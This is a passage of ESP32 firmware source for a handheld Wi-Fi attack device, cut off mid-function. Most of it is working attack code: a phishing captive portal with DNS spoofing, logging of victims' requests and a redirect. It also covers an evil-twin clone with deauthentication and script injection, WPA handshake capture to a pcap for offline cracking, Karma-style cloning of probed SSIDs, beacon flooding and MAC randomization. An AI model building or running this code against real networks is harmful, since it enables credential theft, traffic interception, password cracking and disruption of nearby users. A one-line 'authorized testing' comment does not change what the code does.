  // weighted by 2.4 GHz overlap (1 - |d|/5), normalized 0..100 against the
  // busiest channel. `best` is the quietest channel (ties prefer 1/6/11).
  webServer.on("/api/survey", []() {
    if (!requireAuth()) return;
    double pw[MAX_SCAN];
    int valid = 0;
    for (int i = 0; i < scanCount; i++) {
      pw[i] = 0;
      if (scanCh[i] < 1 || scanCh[i] > 13) continue;   // partial fills (sta sniff)
      pw[i] = pow(10.0, scanRssi[i] / 10.0);
      valid++;
    }
    double score[14] = {0};
    int cnt[14] = {0};
    for (int c = 1; c <= 13; c++) {
      for (int i = 0; i < scanCount; i++) {
        if (pw[i] <= 0) continue;
        int d = abs((int)scanCh[i] - c);
        if (d <= 4) score[c] += pw[i] * (1.0 - d / 5.0);
        if ((int)scanCh[i] == c) cnt[c]++;
      }
    }
    double mx = 0;
    for (int c = 1; c <= 13; c++) if (score[c] > mx) mx = score[c];
    const int pref[13] = {1, 6, 11, 2, 7, 12, 3, 8, 13, 4, 9, 5, 10};
    int best = 1; double bs = -1;
    for (int k = 0; k < 13; k++) {
      int c = pref[k];
      if (bs < 0 || score[c] < bs) { bs = score[c]; best = c; }
    }
    long ageS = (surveyAtMs == 0) ? -1 : (long)((millis() - surveyAtMs) / 1000);
    String j = "{\"ok\":true,\"count\":" + String(valid) +
               ",\"age_s\":" + String(ageS) +
               ",\"best\":" + String(best) + ",\"channels\":[";
    for (int c = 1; c <= 13; c++) {
      if (c > 1) j += ",";
      int n = (mx > 0) ? (int)lround(100.0 * score[c] / mx) : 0;
      j += "{\"ch\":" + String(c) + ",\"aps\":" + String(cnt[c]) +
           ",\"score\":" + String(n) + "}";
    }
    j += "],\"aps\":[";
    bool first = true;
    for (int i = 0; i < scanCount; i++) {
      if (pw[i] <= 0) continue;
      if (!first) j += ",";
      first = false;
      char mac[18]; snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
        scanBssid[i][0], scanBssid[i][1], scanBssid[i][2],
        scanBssid[i][3], scanBssid[i][4], scanBssid[i][5]);
      j += "{\"ssid\":" + jsonStr(scanSsid[i]) +
           ",\"bssid\":\"" + String(mac) + "\"" +
           ",\"ch\":" + String((int)scanCh[i]) +
           ",\"rssi\":" + String((int)scanRssi[i]) +
           ",\"enc\":" + String(scanEnc[i] ? "true" : "false") + "}";
    }
    j += "]}";
    webServer.send(HTTP_CODE, "application/json", j);
  });

  // ---- IR Lab (operator-only): list / replay / delete / export captures ----
  webServer.on("/api/ir/list", []() {
    if (!requireAuth()) return;
    String j = "{\"ok\":true,\"count\":" + String(irSavedCount()) + ",\"slots\":[";
    bool first = true;
    for (int i = 0; i < 8; i++) {
      String lbl = irSlotLabel(i);
      if (!lbl.length()) continue;
      if (!first) j += ",";
      first = false;
      j += "{\"slot\":" + String(i) + ",\"label\":" + jsonStr(lbl) + "}";
    }
    j += "]}";
    webServer.send(HTTP_CODE, "application/json", j);
  });
  webServer.on("/api/ir/replay", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool ok = irReplaySlot(webServer.arg("slot").toInt());
    webServer.send(HTTP_CODE, "application/json", String("{\"ok\":") + (ok ? "true" : "false") + "}");
  });
  webServer.on("/api/ir/delete", HTTP_POST, []() {
    if (!requireAuth()) return;
    bool ok = irDeleteSlot(webServer.arg("slot").toInt());
    webServer.send(HTTP_CODE, "application/json", String("{\"ok\":") + (ok ? "true" : "false") + "}");
  });
  webServer.on("/api/ir/export.json", []() {
    if (!requireAuth()) return;
    webServer.sendHeader("Content-Disposition", "attachment; filename=vexzord-ir.json");
    webServer.send(HTTP_CODE, "application/json", irExportJson());
  });

  // ---- BLE Crypt (operator-only): advertiser timeline + classification ----
  webServer.on("/api/ble/list", []() {
    if (!requireAuth()) return;
    webServer.send(HTTP_CODE, "application/json", bleListJson());
  });
  webServer.on("/api/ble/export.json", []() {
    if (!requireAuth()) return;
    webServer.sendHeader("Content-Disposition", "attachment; filename=vexzord-ble-crypt.json");
    webServer.send(HTTP_CODE, "application/json", bleListJson());
  });

  // ---- HTTP Logger API: last N client requests (operator-only) ----
  webServer.on("/api/httplog", []() {
    if (!requireAuth()) return;
    String j = "{\"count\":" + String(httpLogCount) + ",\"entries\":[";
    int total = min(httpLogCount, HTTPLOG_MAX);
    for (int i = 0; i < total; i++) {
      int idx = (httpLogNext - total + i + HTTPLOG_MAX) % HTTPLOG_MAX;
      HttpLogEntry &e = httpLog[idx];
      if (i) j += ",";
      j += "{\"method\":" + jsonStr(e.method) + ",\"host\":" + jsonStr(e.host)
         + ",\"uri\":" + jsonStr(e.uri) + ",\"ua\":" + jsonStr(e.ua)
         + ",\"age_sec\":" + String((millis() - e.ts) / 1000) + "}";
    }
    j += "]}";
    webServer.send(HTTP_CODE, "application/json", j);
  });

  // Everything else: the WiFi Duck panel while the Duck is active, otherwise
  // the captive-portal login page. Also: HTTP logger, DNS logger, evil redirect.
  webServer.onNotFound([]() {
    // DNS Logger: capture the Host header of every request
    if (dnsLogOn) {
      String host = webServer.hostHeader();
      if (host.length() > 0) {
        int colon = host.indexOf(':');
        if (colon > 0) host = host.substring(0, colon);
        if (host != APIP.toString()) dnsLogCapture(host);
      }
    }

    // HTTP Logger: log every request from victims
    {
      HttpLogEntry &e = httpLog[httpLogNext];
      e.method = (webServer.method() == HTTP_POST) ? "POST" : "GET";
      e.host = webServer.hostHeader();
      e.uri = webServer.uri();
      e.ua = webServer.header("User-Agent");
      if (e.ua.length() > 80) e.ua = e.ua.substring(0, 80);
      e.ts = millis();
      httpLogNext = (httpLogNext + 1) % HTTPLOG_MAX;
      if (httpLogCount < HTTPLOG_MAX) httpLogCount++;
    }

    // Evil Redirect: 302 all victim HTTP to a configured URL
    if (evilRedirect && redirectUrl.length() > 0 && activeProject == PROJ_PORTAL && !twinActive) {
      String uri = webServer.uri();
      if (uri != "/post" && uri != "/admin" && uri != "/settings" && !uri.startsWith("/api/")) {
        webServer.sendHeader("Location", redirectUrl);
        webServer.send(302, "text/plain", "");
        return;
      }
    }

    if (activeProject == PROJ_DUCK) {
      if (!requireAuth()) return;
      webServer.send(HTTP_CODE, "text/html", duckPanel());
    } else if (twinActive) {
      webServer.send(HTTP_CODE, "text/html", injectJs(twinIndex()));
    } else {
      webServer.send(HTTP_CODE, "text/html", index());
    }
  });
}

// Bring the captive-portal AP + DNS + web server up and switch to the
// live dashboard.
void randomizeMAC() {
  if (!macRandomize) return;
  uint8_t mac[6] = { 0x02, 0, 0, 0, 0, 0 };
  for (int i = 1; i < 6; i++) mac[i] = (uint8_t)random(256);
  esp_wifi_set_mac(WIFI_IF_AP, mac);
}

void startPortal() {
  activeProject = PROJ_PORTAL;
  WiFi.mode(WIFI_AP);
  randomizeMAC();
  WiFi.softAPConfig(APIP, APIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(cfgSsid.c_str());
  dnsServer.start(DNS_PORT, "*", APIP);  // DNS spoofing (HTTP only)
  webServer.begin();
  portalStarted = true;

  if (webhookOn && staSSID.length() > 0) staConnect();

  appState = ST_RUNNING;
  showQR = false;
  drawMainScreen();
  previous = capcount;  // avoid an immediate redraw on the first loop tick
  dotOn = true;
  lastTick = millis();
}

// Tear the portal down and go back to idle (used when returning to the menu).
void stopPortal() {
  if (portalStarted) {
    dnsServer.stop();
    webServer.stop();
    if (staConnected) { WiFi.disconnect(true); staConnected = false; }
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    portalStarted = false;
  }
  twinActive = false;   // leaving the portal also ends any evil-twin deauth
  showQR = false;
  blinkRemaining = 0;
  ledWrite(false);  // LED off (no-op when LED_PIN < 0)
  saveLifetime(true);  // flush any pending lifetime counter to NVS
}

// -------- Evil Twin: scan, pick a target, clone + deauth --------

// Scan 2.4GHz for nearby APs and keep up to MAX_SCAN cloneable (named) ones.
void scanNetworks() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);
  delay(80);
  int n = WiFi.scanNetworks(false, true);   // blocking, include hidden
  scanCount = 0;
  for (int i = 0; i < n && scanCount < MAX_SCAN; i++) {
    String s = WiFi.SSID(i);
    if (s.length() == 0) continue;           // can't clone a hidden / blank SSID
    scanSsid[scanCount] = s;
    uint8_t *b = WiFi.BSSID(i);
    if (b) memcpy(scanBssid[scanCount], b, 6);
    scanCh[scanCount]   = (uint8_t)WiFi.channel(i);
    scanRssi[scanCount] = (int8_t)WiFi.RSSI(i);
    scanEnc[scanCount]  = (WiFi.encryptionType(i) != WIFI_AUTH_OPEN);
    scanCount++;
  }
  surveyAtMs = millis();               // dashboard survey freshness (/api/survey)
  WiFi.scanDelete();
}

#define SCAN_VIS 5   // network rows visible at once (the list scrolls)

// Render the target-picker list (networks + Rescan + Back).
void drawScanMenu() {
  fillBgBand(0, 135);
  uiHeaderBar("SELECT TARGET", true);
  drawBatteryAt(206, 6, C_BONE_DIM, C_HDR_MID);

  int total = scanCount + 2;                  // + Rescan + Back
  if (scanSel < scanTop)             scanTop = scanSel;
  if (scanSel >= scanTop + SCAN_VIS) scanTop = scanSel - SCAN_VIS + 1;

  if (scanCount == 0) {
    M5.Lcd.setTextSize(1);
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.setTextDatum(ML_DATUM);
    M5.Lcd.drawString("No networks found.", 12, 34);
  }

  const int y0 = 30, rowH = 19;
  for (int r = 0; r < SCAN_VIS; r++) {
    int idx = scanTop + r;
    if (idx >= total) break;
    int y  = y0 + r * rowH;
    int yc = y + 8;
    bool sel = (idx == scanSel);
    uint16_t body = sel ? C_SEL : C_PANEL;
    uint16_t fg   = sel ? C_BONE_HI : C_BONE_DIM;
    uiCard(6, y, 228, rowH - 3, sel);
    M5.Lcd.setTextSize(1);
    if (idx < scanCount) {
      String s = scanSsid[idx];
      if (s.length() > 15) s = s.substring(0, 14) + "~";
      M5.Lcd.setTextDatum(ML_DATUM);
      M5.Lcd.setTextColor(fg, body);
      M5.Lcd.drawString(s, 12, yc);
      String meta = String("ch") + (int)scanCh[idx] + " " + (int)scanRssi[idx] + (scanEnc[idx] ? " #" : " o");
      M5.Lcd.setTextDatum(MR_DATUM);
      M5.Lcd.setTextColor(sel ? C_BONE_HI : C_ASH, body);
      M5.Lcd.drawString(meta, 210, yc);
      int bars = (scanRssi[idx] > -50) ? 4 : (scanRssi[idx] > -60) ? 3 : (scanRssi[idx] > -70) ? 2 : 1;
      for (int b = 0; b < 4; b++)   // signal bars, blood-filled by strength
        M5.Lcd.fillRect(214 + b * 4, yc + 4 - (b + 1) * 2, 3, (b + 1) * 2,
                        b < bars ? C_ACCENT2 : C_LINE);
    } else {
      M5.Lcd.setTextDatum(ML_DATUM);
      M5.Lcd.setTextColor(fg, body);
      M5.Lcd.drawString(idx == scanCount ? "Rescan" : "Back", 12, yc);
    }
  }

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString("B:move  A:select", 6, 134);
  M5.Lcd.setTextDatum(BR_DATUM);
  M5.Lcd.drawString(String(scanSel + 1) + "/" + String(total), 234, 134);
  drawBloodFrame();
}

// Show a brief "scanning" splash, run the scan, then show the picker.
void runScan() {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("SELECT TARGET", 8, 13);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG);
  M5.Lcd.drawString("Scanning Wi-Fi...", 120, 74);
  drawBloodFrame();
  scanNetworks();
  scanSel = 0; scanTop = 0;
  drawScanMenu();
}

// Enter the Evil Twin target picker.
void enterScan(ScanPurpose purpose) {
  scanPurpose = purpose;          // target selection starts a twin or a capture
  appState = ST_MENU_SCAN;
  runScan();
}

// -------- WPA capture: pcap writer + promiscuous sniffer --------

static void pcapU32(File &f, uint32_t v) { f.write((uint8_t*)&v, 4); }
static void pcapU16(File &f, uint16_t v) { f.write((uint8_t*)&v, 2); }

// Standard libpcap global header, little-endian, link type 105 (802.11).
void pcapWriteGlobalHeader(File &f) {
  pcapU32(f, 0xa1b2c3d4);                 // magic
  pcapU16(f, 2); pcapU16(f, 4);           // version 2.4
  pcapU32(f, 0); pcapU32(f, 0);           // thiszone / sigfigs
  pcapU32(f, 65535);                      // snaplen
  pcapU32(f, LINKTYPE_IEEE802_11);
}
void pcapWriteRecord(File &f, const uint8_t *d, uint16_t len, uint32_t ts_ms) {
  pcapU32(f, ts_ms / 1000);
  pcapU32(f, (ts_ms % 1000) * 1000);
  pcapU32(f, len); pcapU32(f, len);
  f.write(d, len);
}

// Promiscuous RX callback -- kept short: it only triages target beacons and
// EAPOL key frames into the ring. The flash write happens in loop() (sniffDrain)
// so the WiFi task never blocks on LittleFS.
void sniffCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  (void)type;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *fr = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24) return;

  uint8_t fc0  = fr[0];
  uint8_t ft   = (fc0 >> 2) & 0x3;        // frame type
  uint8_t fsub = (fc0 >> 4) & 0xF;        // subtype
  uint8_t kind = 0xFF;

  if (ft == 0 && fsub == 8) {             // management beacon
    if (sniffBeacons < 3 && memcmp(fr + 16, twinBSSID, 6) == 0) kind = 0;  // addr3 = BSSID
  } else if (ft == 2) {                   // data frame -> look for EAPOL
    int hdr = 24;
    if (fsub & 0x08) hdr += 2;            // QoS data carries a 2-byte QoS control
    if ((fr[1] & 0x03) == 0x03) hdr += 6; // 4-address frame
    if (len >= hdr + 8) {
      const uint8_t *llc = fr + hdr;
      if (llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03 &&
          llc[6] == 0x88 && llc[7] == 0x8E) kind = 1;   // LLC/SNAP ethertype 0x888E
    }
  }
  if (kind == 0xFF) return;               // not interesting

  int next = (sniffHead + 1) % SNIFF_QLEN;
  if (next == sniffTail) return;          // ring full: drop (rare for key frames)
  int cp = (len > SNIFF_MAXLEN) ? SNIFF_MAXLEN : len;
  sniffQ[sniffHead].len  = cp;
  sniffQ[sniffHead].kind = kind;
  sniffQ[sniffHead].ts   = millis();
  memcpy(sniffQ[sniffHead].data, fr, cp);
  sniffHead = next;
}

// Flush queued frames to the pcap (called from loop()).
void sniffDrain() {
  while (sniffTail != sniffHead) {
    SniffPkt &pk = sniffQ[sniffTail];
    if (pcapFile) { pcapWriteRecord(pcapFile, pk.data, pk.len, pk.ts); sniffFrames++; }
    if (pk.kind == 0) sniffBeacons++; else sniffEapol++;
    sniffTail = (sniffTail + 1) % SNIFF_QLEN;
  }
  if (pcapFile) pcapFile.flush();
}

// Status card (counters + battery), redrawn without a full repaint.
void drawSniffStatus() {
  M5.Lcd.fillRoundRect(8, 90, 224, 38, 8, C_CARD);
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("EAPOL KEYS", 16, 96);
  M5.Lcd.setTextSize(3);
  M5.Lcd.setTextColor(sniffEapol ? C_COUNT : C_MUTED, C_CARD);
  M5.Lcd.drawString(String(sniffEapol), 16, 105);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextDatum(TR_DATUM);
  M5.Lcd.setTextColor(C_MUTED, C_CARD);
  M5.Lcd.drawString("beacons " + String(sniffBeacons), 224, 98);
  M5.Lcd.drawString("deauth " + String(twinDeauthCount), 224, 112);
  M5.Lcd.setTextDatum(TL_DATUM);

  // Reactive mascot: eyes flare and the jaw drops when a fresh handshake lands.
  static unsigned long prevEapol = 0;
  static int sframe = 0; sframe++;
  bool thrilled = (sniffEapol > prevEapol);
  if (thrilled) logEvent(EV_HANDSHAKE, "EAPOL frames x" + String(sniffEapol));
  prevEapol = sniffEapol;
  drawMascotSkull(118, 112, thrilled,
                  (thrilled || sniffEapol) ? C_EYE : C_EYEDIM,
                  !thrilled && (sframe % 4 == 0));

  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);
}

void drawSniffScreen() {
  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("WPA CAPTURE", 112, 13);
  drawStatusDot(true);

  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("TARGET  ch" + String((int)twinChannel), 8, 31);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG);
  String s = twinSSID; if (s.length() > 18) s = s.substring(0, 17) + "~";
  M5.Lcd.drawString(s, 8, 41);

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString("Deauth + sniff. Pull /capture.pcap", 8, 64);
  M5.Lcd.drawString("from the portal, crack offline.", 8, 75);

  drawSniffStatus();
  drawBloodFrame();
}

// Start capturing on the chosen scan entry: lock the channel, open the pcap,
// and go into promiscuous mode. loop() does the deauth + flush while in ST_SNIFF.
void startSniff(int idx) {
  twinSSID = scanSsid[idx];
  memcpy(twinBSSID, scanBssid[idx], 6);
  twinChannel = scanCh[idx] ? scanCh[idx] : 1;
  sniffEapol = sniffBeacons = sniffFrames = 0;
  twinDeauthCount = 0;
  sniffHead = sniffTail = 0;

  LittleFS.remove(PCAP_FILE);                 // fresh capture each session
  pcapFile = LittleFS.open(PCAP_FILE, FILE_WRITE);
  if (pcapFile) pcapWriteGlobalHeader(pcapFile);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);
  delay(50);
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&sniffCb);
  esp_wifi_set_channel(twinChannel, WIFI_SECOND_CHAN_NONE);

  sniffActive = true;
  appState = ST_SNIFF;
  lastDeauth = millis();
  lastTick = millis();
  drawSniffScreen();
}

void stopSniff() {
  if (sniffActive) {
    esp_wifi_set_promiscuous(false);
    sniffDrain();
    if (pcapFile) pcapFile.close();
    WiFi.mode(WIFI_OFF);
    sniffActive = false;
  }
}

// Stream the captured .pcap from flash (operator-only, served by the portal).
void sendPcap() {
  File f = LittleFS.open(PCAP_FILE, FILE_READ);
  if (!f || f.size() == 0) {
    if (f) f.close();
    webServer.send(404, "text/plain", "No capture yet. Run Capture WPA from the device first.");
    return;
  }
  webServer.sendHeader("Content-Disposition", "attachment; filename=handshake.pcap");
  webServer.streamFile(f, "application/vnd.tcpdump.pcap");
  f.close();
}

// -------- Web file manager (LittleFS) --------
// Operator-only page to browse / download / delete everything on the flash FS
// (captures, saved Duck payloads, the handshake pcap, ...).

static void fsRows(const String &dirPath, String &rows) {
  File dir = LittleFS.open(dirPath);
  if (!dir || !dir.isDirectory()) return;
  for (File e = dir.openNextFile(); e; e = dir.openNextFile()) {
    String full = String(e.name());
    if (!full.startsWith("/")) full = (dirPath == "/" ? String("/") : dirPath + "/") + full;
    if (e.isDirectory()) { fsRows(full, rows); continue; }       // recurse one level (e.g. /duck)
    rows += "<tr><td class=\"p\">" + attrEsc(full) + "</td>"
            "<td class=\"s\">" + String((unsigned long)e.size()) + "</td>"
            "<td class=\"a\"><a class=\"btn\" href=\"/fs/get?path=" + full + "\">&#8681;</a> "
            "<a class=\"btn del\" href=\"/fs/del?path=" + full +
            "\" onclick=\"return confirm('Delete " + full + " ?')\">&#10006;</a></td></tr>";
  }
}

String filesPage() {
  String rows;
  fsRows("/", rows);
  size_t used = LittleFS.usedBytes(), tot = LittleFS.totalBytes();
  String css =
    ":root{--bg:#0d0708;--card:#1a1012;--line:#3a1c1e;--txt:#e9e2e2;--mut:#b09a9a;--accent:#c01818;--danger:#e5484d}"
    "*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--txt);font-family:-apple-system,Segoe UI,Roboto,Helvetica,Arial,sans-serif;line-height:1.5}"
    ".top{background:linear-gradient(90deg,#3a0607,#b11212);padding:18px 20px;border-bottom:3px solid #6e0a0a}"
    ".top h1{margin:0;font-size:20px}.top p{margin:3px 0 0;color:#f0c9c9;font-size:13px}"
    ".wrap{max-width:900px;margin:0 auto;padding:16px}"
    "table{width:100%;border-collapse:collapse;background:var(--card);border:1px solid var(--line);border-radius:12px;overflow:hidden}"
    "th,td{padding:10px 12px;border-bottom:1px solid var(--line);text-align:left;font-size:14px}"
    "tbody tr:last-child td{border-bottom:none}"
    "thead th{background:#10131a;color:var(--mut);font-size:12px;text-transform:uppercase;letter-spacing:.5px}"
    "td.s{color:var(--mut);white-space:nowrap}td.a{white-space:nowrap;text-align:right}"
    ".p{word-break:break-all;font-family:ui-monospace,Menlo,Consolas,monospace}"
    ".btn{display:inline-block;padding:5px 10px;border-radius:8px;border:1px solid var(--line);color:var(--txt);text-decoration:none}"
    ".btn.del{border-color:var(--danger);color:#ff9a9d}"
    ".bar{margin:0 0 14px}.bar a{color:#ff8a8a;text-decoration:none;font-size:14px}"
    ".note{color:var(--mut);font-size:12px;margin:12px 0}";
  return
    "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>" + attrEsc(cfgSsid) + " :: Files</title><style>" + css + "</style></head><body>"
    "<div class=\"top\"><h1>&#128193; Flash files</h1><p>LittleFS &middot; " +
    String((unsigned long)(used / 1024)) + " / " + String((unsigned long)(tot / 1024)) + " KB used</p></div>"
    "<div class=\"wrap\"><div class=\"bar\"><a href=\"/admin\">&#8592; Back to dashboard</a></div>"
    "<table><thead><tr><th>Path</th><th>Size</th><th></th></tr></thead><tbody>" +
    (rows.length() ? rows : String("<tr><td colspan=\"3\" class=\"note\">Filesystem is empty.</td></tr>")) +
    "</tbody></table>"
    "<p class=\"note\">Download pulls the raw file; delete is permanent. Removing /captures.log or /handshake.pcap also clears that loot.</p>"
    "</div></body></html>";
}

void sendFileGet() {
  String path = webServer.arg("path");
  if (path.length() == 0 || path[0] != '/') { webServer.send(400, "text/plain", "bad path"); return; }
  File f = LittleFS.open(path, FILE_READ);
  if (!f || f.isDirectory()) { if (f) f.close(); webServer.send(404, "text/plain", "not found"); return; }
  String base = path.substring(path.lastIndexOf('/') + 1);
  webServer.sendHeader("Content-Disposition", "attachment; filename=" + base);
  webServer.streamFile(f, "application/octet-stream");
  f.close();
}

// ======================= Recon (probe sniff / beacon flood / karma) =======================
// Passive recon + two active toys. Probe Sniffer lists the SSIDs nearby phones
// are searching for; Karma clones the most-wanted one into an open portal with a
// tap; Beacon Flood spams a pile of junk SSIDs. Authorized testing only.

#define PROBE_MAX 20
String   probeSsid[PROBE_MAX];
uint16_t probeHits[PROBE_MAX];
int      probeCount = 0;

// Lock-free staging ring filled by the promiscuous callback, merged in loop().
#define PROBE_Q 24
struct ProbePkt { char ssid[33]; };
static ProbePkt     probeQ[PROBE_Q];
static volatile int probeHead = 0, probeTail = 0;

uint8_t       reconChannel = 1;     // current hop channel
unsigned long lastHop = 0;

// Probe-request RX callback: pull the requested SSID (first tag) and stage it.
void probeCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  (void)type;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *fr = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 26) return;
  uint8_t fc0 = fr[0];
  if (((fc0 >> 2) & 3) != 0 || ((fc0 >> 4) & 0xF) != 4) return;  // not a probe request
  int tp = 24;                          // tagged params start right after the header
  if (fr[tp] != 0) return;              // first element must be the SSID (id 0)
  int sl = fr[tp + 1];
  if (sl < 1 || sl > 32 || tp + 2 + sl > len) return;  // skip wildcard / malformed
  int next = (probeHead + 1) % PROBE_Q;
  if (next == probeTail) return;        // ring full
  memcpy(probeQ[probeHead].ssid, fr + tp + 2, sl);
  probeQ[probeHead].ssid[sl] = 0;
  probeHead = next;
}

// Merge staged probes into the deduped list (called from loop). Returns true if
// the list changed (so the screen is only repainted when needed).
bool probeDrain() {
  bool changed = false;
  while (probeTail != probeHead) {
    String s = String(probeQ[probeTail].ssid);
    probeTail = (probeTail + 1) % PROBE_Q;
    int f = -1;
    for (int i = 0; i < probeCount; i++) if (probeSsid[i] == s) { f = i; break; }
    if (f >= 0) { probeHits[f]++; changed = true; }
    else if (probeCount < PROBE_MAX) { probeSsid[probeCount] = s; probeHits[probeCount] = 1; probeCount++; changed = true; }
  }
  return changed;
}

// Index of the most-requested SSID (for Karma's one-tap clone).
int probeTopIdx() {
  int best = -1;
  for (int i = 0; i < probeCount; i++) if (best < 0 || probeHits[i] > probeHits[best]) best = i;
  return best;
}

void drawProbeScreen(bool karma) {
  fillBgBand(0, 135);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(ML_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString(karma ? "KARMA" : "PROBES", 8, 13);
  drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);

  const int rows = 6, y0 = 32, rowH = 15;
  if (probeCount == 0) {
    M5.Lcd.setTextSize(1);
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("Listening for probe requests...", 10, 42);
  }
  int top = probeTopIdx();
  for (int r = 0; r < rows && r < probeCount; r++) {
    int y = y0 + r * rowH;
    M5.Lcd.setTextSize(1);
    String s = probeSsid[r]; if (s.length() > 24) s = s.substring(0, 23) + "~";
    M5.Lcd.setTextDatum(ML_DATUM);
    M5.Lcd.setTextColor((r == top) ? C_ACCENT2 : C_MUTED, C_BG);
    M5.Lcd.drawString(s, 10, y + 6);
    M5.Lcd.setTextDatum(MR_DATUM);
    M5.Lcd.setTextColor(C_MUTED, C_BG);
    M5.Lcd.drawString("x" + String(probeHits[r]), 232, y + 6);
  }

  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED);
  M5.Lcd.setTextDatum(BL_DATUM);
  M5.Lcd.drawString(karma ? "A:clone top  holdB:back" : "holdB:back", 6, 134);
  M5.Lcd.setTextDatum(BR_DATUM);
  M5.Lcd.drawString("ch" + String((int)reconChannel) + "  " + String(probeCount), 234, 134);
  drawBloodFrame();
}

// Shared start for the promiscuous probe recon (Probe Sniffer + Karma).
void startProbeRecon(AppState st) {
  probeCount = 0; probeHead = probeTail = 0;
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false);
  delay(50);
  esp_wifi_set_promiscuous(true);
  wifi_promiscuous_filter_t filt;
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(&probeCb);
  reconChannel = 1;
  esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
  appState = st;
  lastTick = millis(); lastHop = millis();
  drawProbeScreen(st == ST_KARMA);
}
void startProbeSniffer() { startProbeRecon(ST_PROBE); }
void startKarma()        { startProbeRecon(ST_KARMA); }

void stopProbeRecon() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_OFF);
}

// Clone the given SSID into an open captive portal (reuses the whole portal
// stack). cfgSsid is set in RAM only (not persisted), so the AP + dashboard show
// the cloned name; a reboot or a /settings change restores the configured one.
void karmaClone(const String &ssid) {
  stopProbeRecon();
  cfgSsid = ssid;
  startPortal();        // -> ST_RUNNING, open AP named `ssid` + captive portal
}

// ---- Beacon flood ----
static const char* BEACON_LIST[] = {
  "FBI Surveillance Van", "Free Public WiFi", "Pretty Fly for a WiFi",
  "Virus.exe", "Mom Use This One", "Hack Me If You Can", "Loading...",
  "NSA Listening Post", "Area 51", "It Hurts When IP", "Drop It Like Its Hotspot",
  "Nacho WiFi", "Winternet Is Coming", "The LAN Before Time"
};
#define BEACON_N ((int)(sizeof(BEACON_LIST) / sizeof(BEACON_LIST[0])))
unsigned long beaconSent = 0;
unsigned long lastBeacon = 0;
static uint8_t beaconBuf[128];

// Assemble a minimal 802.11 beacon for `ssid` on `ch` sourced from `bssid`.
int buildBeacon(const char *ssid, uint8_t ch, const uint8_t *bssid) {
  int n = 0;
  beaconBuf[n++] = 0x80; beaconBuf[n++] = 0x00;            // beacon
  beaconBuf[n++] = 0x00; beaconBuf[n++] = 0x00;            // duration
  for (int i = 0; i < 6; i++) beaconBuf[n++] = 0xFF;       // dst = broadcast
  for (int i = 0; i < 6; i++) beaconBuf[n++] = bssid[i];   // src
  for (int i = 0; i < 6; i++) beaconBuf[n++] = bssid[i];   // bssid
  beaconBuf[n++] = 0x00; beaconBuf[n++] = 0x00;            // seq
  for (int i = 0; i < 8; i++) beaconBuf[n++] = 0x00;       // timestamp
  beaconBuf[n++] = 0x64; beaconBuf[n++] = 0x00;            // beacon interval
  beaconBuf[n++] = 0x01; beaconBuf[n++] = 0x04;            // capabilities (ESS)
  int sl = strlen(ssid); if (sl > 32) sl = 32;
  beaconBuf[n++] = 0x00; beaconBuf[n++] = (uint8_t)sl;     // SSID element
  memcpy(beaconBuf + n, ssid, sl); n += sl;
  beaconBuf[n++] = 0x01; beaconBuf[n++] = 0x08;            // supported rates
